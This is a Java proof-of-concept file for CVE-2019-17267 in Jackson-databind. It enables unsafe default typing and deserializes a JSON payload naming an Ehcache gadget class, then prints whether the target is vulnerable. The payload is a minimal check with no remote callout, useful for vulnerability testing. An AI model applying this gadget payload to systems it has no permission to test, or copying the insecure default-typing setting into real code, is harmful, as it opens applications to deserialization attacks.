package poc;

import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.annotation.JsonTypeInfo;

public class CVE201917267PoC {
    public static void main(String[] args) throws Exception {
        ObjectMapper mapper = new ObjectMapper();

        // enable default typing (public API)
        // NON_FINAL is the setting commonly used in PoCs for polymorphic typing
        mapper.enableDefaultTyping(ObjectMapper.DefaultTyping.NON_FINAL, JsonTypeInfo.As.PROPERTY);

        // Minimal test payload that requests instantiation of the EHCache JTA lookup gadget.
        // This payload is a simple example that asks Jackson to create an instance of the target class.
        // If the class is on the classpath and deserialization is allowed, this will attempt to instantiate it.
        String payload = "{\"@class\":\"net.sf.ehcache.hibernate.EhcacheJtaTransactionManagerLookup\"}";

        System.out.println("Using Jackson: " + mapper.getClass().getName());
        System.out.println("Payload: " + payload);

        try {
            Object o = mapper.readValue(payload, Object.class);
            System.out.println("Deserialization succeeded: " + (o == null ? "null" : o.getClass().getName()));
            System.out.println(">>> VULNERABLE: target class was deserialized.");
        } catch (Throwable e) {
            System.out.println("Deserialization failed (blocked or class absent). Exception:");
            e.printStackTrace(System.out);
            System.out.println(">>> NOT VULNERABLE (patched or class not present).");
        }
    }
}

